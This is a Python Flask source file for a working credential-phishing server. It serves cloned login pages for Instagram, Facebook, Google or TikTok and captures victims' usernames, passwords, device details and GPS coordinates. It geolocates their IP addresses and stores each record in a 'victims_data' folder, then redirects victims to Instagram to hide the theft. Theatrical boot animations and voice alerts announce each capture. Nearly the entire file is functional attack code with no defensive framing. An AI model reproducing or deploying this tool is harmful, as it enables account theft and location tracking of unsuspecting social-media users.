# ==============================================================================
# KHAN WORLD SILENT ELITE ENGINE - VERSION 1.0.0
# FEATURES: Extreme RGB Visuals, Silent Mode, Multi-Threaded Core, CORS Integrated
# ==============================================================================

import os, datetime, time, sys, random, requests, json, threading, psutil, subprocess
from flask import Flask, render_template, request, jsonify
from flask_cors import CORS # <--- Fixed: Communication error solve karne ke liye
from rich.panel import Panel
from rich.console import Console
from rich.table import Table
from rich.progress import Progress, SpinnerColumn, TextColumn, BarColumn, TaskProgressColumn, TimeElapsedColumn
from rich import print as rprint
from rich.text import Text
from rich.align import Align
from rich.live import Live
from rich.layout import Layout
from ua_parser import user_agent_parser

# --- INITIALIZATION ---
app = Flask(__name__)
CORS(app) # <--- Fixed: Iske bina browser data block kar deta hai
console = Console()

TARGET_COUNT = 0
TARGET_TRACKER = {} 
VICTIMS_DIR = "victims_data"
SELECTED_TEMPLATE = "login.html" 

# --- VOICE SYSTEM START ---
AUDIO_DIR = "audio_assets" 

def setup_voice_assets():
    if not os.path.exists(AUDIO_DIR): os.makedirs(AUDIO_DIR)
    sounds = {
        "welcome.mp3": "Welcome to Khan Hacking World. Systems initialized in few seconds.",
        "captured.mp3": "Target Detected. Data captured."
    }
    for filename, text in sounds.items():
        path = os.path.join(AUDIO_DIR, filename)
        if not os.path.exists(path):
            try:
                subprocess.run(["edge-tts", "--text", text, "--voice", "en-US-ChristopherNeural", "--write-media", path], check=True)
            except: pass

def play_voice(filename):
    def _play():
        path = os.path.join(AUDIO_DIR, filename)
        if os.path.exists(path):
            try:
                # Optimized for Kali audio stability
                subprocess.run(["mpg123", "-q", "--buffer", "1024", path]) 
            except: pass
    threading.Thread(target=_play).start()

# --- INTELLIGENCE & BOOT (SAME AS ORIGINAL) ---
MASTER_LOG_FILE = os.path.join(VICTIMS_DIR, "master_log.txt")
SERVER_START_TIME = datetime.datetime.now()
SYSTEM_KEY = "KHAN-SILENT-" + str(random.randint(100000, 999999))

if not os.path.exists(VICTIMS_DIR): os.makedirs(VICTIMS_DIR)

def get_network_intel(ip_address):
    if ip_address in ["127.0.0.1", "localhost"] or ip_address.startswith("192.168"):
        return {"address": "INTERNAL_LOCAL", "isp": "Local Host", "as": "N/A", "proxy": "No"}
    try:
        url = f"http://ip-api.com/json/{ip_address}?fields=status,country,regionName,city,zip,lat,lon,isp,as,proxy,query"
        res = requests.get(url, timeout=10).json()
        if res.get('status') == 'success':
            return {
                "address": f"{res.get('city')}, {res.get('regionName')}, {res.get('country')}",
                "maps": f"https://www.google.com/maps?q={res.get('lat')},{res.get('lon')}",
                "isp": res.get('isp'), "as": res.get('as')
            }
        return {"address": "FIREWALL_RESTRICTED"}
    except: return {"address": "INTEL_FAILURE"}

def run_boot_sequence():
    setup_voice_assets()
    os.system('clear')
    colors = ["red", "green", "blue", "magenta", "cyan", "yellow", "white"]
    for _ in range(40):
        line = "".join(random.choice("01$#@!&*ABCDEF") for _ in range(console.width))
        c = random.choice(colors) 
        rprint(f"[bold {c}]{line}[/bold {c}]") 
        time.sleep(0.015)
    
    os.system('clear')
    with Progress(SpinnerColumn(spinner_name="simpleDots"), TextColumn("[bold red]{task.description}"), BarColumn(bar_width=50, pulse_style="bold magenta"), TaskProgressColumn(), TimeElapsedColumn()) as progress:
        t1 = progress.add_task("[Initializing Stealth Core...]", total=100)
        t2 = progress.add_task("[Bypassing Security Protocols...]", total=100)
        t3 = progress.add_task("[Establishing Secure Sockets...]", total=100)
        while not progress.finished:
            progress.update(t1, advance=random.uniform(1, 4))
            progress.update(t2, advance=random.uniform(0.5, 3))
            progress.update(t3, advance=random.uniform(2, 5))
            time.sleep(0.08)

    logo = r"""
██╗  ██╗██╗  ██╗ █████╗ ███╗   ██╗     ██╗     ██╗ ██████╗ ██████╗ ██╗     ██████╗ 
██║ ██╔╝██║  ██║██╔══██╗████╗  ██║     ██║     ██║██╔═══██╗██╔══██╗██║     ██╔══██╗
█████╔╝ ███████║███████║██╔██╗ ██║     ██║ █╗ ██║██║   ██║██████╔╝██║     ██║  ██║
██╔═██╗ ██╔══██║██╔══██║██║╚██╗██║     ██║███╗██║██║   ██║██╔══██╗██║     ██║  ██║
██║  ██╗██║  ██║██║  ██║██║ ╚████║     ╚███╔███╔╝╚██████╔╝██║  ██║███████╗██████╔╝
╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═══╝      ╚══╝╚══╝  ╚═════╝ ╚═╝  ╚═╝╚══════╝╚═════╝"""
    
    for _ in range(3):
        for col in ["red", "cyan", "magenta"]:
            os.system('clear')
            rprint(Align.center(f"[bold {col}]{logo}[/bold {col}]"))
            rprint(Align.center(f"[bold white]\nKHAN WORLD PROTOCOLS | ID: {SYSTEM_KEY}[/bold white]"))
            time.sleep(0.15)

    rprint(Panel(Align.center(f"[bold green]SYSTEM OPERATIONAL (SILENT MODE)[/bold green]\n[bold yellow]LISTENING ON PORT 5000[/bold yellow]\n[bold blink red]AWAITING TARGET DATA...[/bold blink red]"), title=f"KHAN_ELITE_ENGINE_v9", border_style="bold blue", padding=(1, 2)))
    play_voice("welcome.mp3")

# --- DATA PROCESSING ---
def process_data(packet):
    global TARGET_COUNT
    target_ip = packet['ip']
    unique_visual_key = f"{target_ip}_{packet.get('model', 'Unknown')}"
    
    if unique_visual_key not in TARGET_TRACKER:
        TARGET_COUNT += 1
        TARGET_TRACKER[unique_visual_key] = {"id": TARGET_COUNT, "entries": 0}
    
    TARGET_TRACKER[unique_visual_key]["entries"] += 1
    t_id = TARGET_TRACKER[unique_visual_key]["id"]
    e_id = TARGET_TRACKER[unique_visual_key]["entries"]

    storage_folder = target_ip.replace(".", "_")
    target_dir = os.path.join(VICTIMS_DIR, f"IP_{storage_folder}")
    if not os.path.exists(target_dir): os.makedirs(target_dir)

    table = Table(title=f"[bold blink red]⚔️ SHARED NETWORK ACCESS | TARGET {t_id} | ENTRY {e_id} ⚔️[/bold blink red]", border_style="bold magenta", show_lines=True, header_style="bold yellow")
    table.add_column("INTELLIGENCE LAYER", style="bold cyan", justify="right")
    table.add_column("EXTRACTED DATA", style="bold white")
    table.add_row("TIMESTAMP", packet['time'])
    table.add_row("USERNAME", f"[bold yellow]{packet['user']}[/bold yellow]")
    table.add_row("PASSWORD", f"[bold red]{packet['pass']}[/bold red]")
    table.add_row("IP / ISP", f"{packet['ip']} \n({packet['intel'].get('isp')})")
    table.add_row("DEVICE MODEL", f"[bold green]{packet.get('model', 'Unknown Device')}[/bold green]")
    table.add_row("REQUESTED SERVICE", f"[bold magenta]{packet.get('service', 'N/A')}[/bold magenta]")
    
    if packet.get('lat'):
        table.add_row("EXACT GPS MAP", f"[underline yellow]https://www.google.com/maps?q={packet['lat']},{packet['lon']}[/underline yellow]")
    else:
        table.add_row("EXACT GPS MAP", "[red]Permission Denied[/red]")

    rprint(Panel(table, border_style="bold green", expand=True, width=console.width))
    with open(os.path.join(target_dir, f"target_{t_id}_entry_{e_id}.json"), "w") as f: json.dump(packet, f, indent=4)
    with open(MASTER_LOG_FILE, "a") as f: f.write(f"[{packet['time']}] IP: {target_ip} | {packet['user']} | Service: {packet.get('service')}\n")
    play_voice("captured.mp3")

# --- SERVER ROUTES ---
@app.route('/')
def home(): 
    return render_template(SELECTED_TEMPLATE)

@app.route('/login', methods=['POST'])
def login():
    try:
        data = request.get_json()
        ip = request.headers.get('CF-Connecting-IP') or request.headers.get('X-Forwarded-For', request.remote_addr).split(',')[0].strip()
        intel = get_network_intel(ip)
        
        packet = {
            "time": datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "user": data.get('user'), "pass": data.get('pass'), "ip": ip, "intel": intel, 
            "model": data.get('model', 'Unknown Device'), "memory": data.get('memory', 'N/A'),
            "cpu": data.get('cpu', 'N/A'), "vendor": data.get('vendor', 'N/A'),
            "service": data.get('service', 'General Audit'), "lat": data.get('lat'), "lon": data.get('lon')
        }
        threading.Thread(target=process_data, args=(packet,)).start()
        return jsonify({"status": "intercepted", "redirect": "https://www.instagram.com"})
    except Exception as e:
        return jsonify({"status": "error", "message": str(e)}), 500

# --- MAIN ENTRY ---
if __name__ == '__main__':
    run_boot_sequence()
    rprint("\n[bold cyan]Select Operational Template:[/bold cyan]")
    rprint("[yellow]1. Instagram (Nexus Elite)[/yellow]")
    rprint("[yellow]2. Facebook Premium[/yellow]")
    rprint("[yellow]3. Google Recovery Node[/yellow]")
    rprint("[yellow]4. TikTok Viral Boost[/yellow]") # Added TikTok integration
    
    choice = input("\nEnter Choice (1-4): ")
    templates = {'1': 'login.html', '2': 'facebook.html', '3': 'google.html', '4': 'tiktok.html'}
    SELECTED_TEMPLATE = templates.get(choice, 'login.html')

    rprint(f"\n[bold green]Launching Engine with {SELECTED_TEMPLATE}...[/bold green]")
    app.run(port=5000, host='0.0.0.0', debug=False, threaded=True)
